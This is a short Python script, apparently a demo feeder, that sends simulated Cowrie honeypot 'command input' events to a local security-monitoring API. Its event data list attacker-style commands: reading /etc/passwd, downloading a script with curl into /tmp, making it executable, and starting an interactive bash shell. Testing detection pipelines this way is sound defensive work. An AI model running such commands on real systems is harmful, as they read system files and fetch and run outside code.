import os, requests
BASE=os.getenv("BACKEND_URL","http://localhost:8000"); KEY=os.getenv("ACIS_API_KEY","dev-acis-key")
cmds=["whoami","cat /etc/passwd","curl http://local/p.sh -o /tmp/p.sh","chmod +x /tmp/p.sh","bash -i"]
for c in cmds:
    payload={"source_system":"cowrie","event_type":"cowrie.command.input","attacker_ip":"198.51.100.23","session_id":"cowrie-demo","normalized":{"command":c},"raw":{"eventid":"cowrie.command.input","input":c}}
    print(requests.post(f"{BASE}/api/events",headers={"X-ACIS-Key":KEY},json=payload).json())
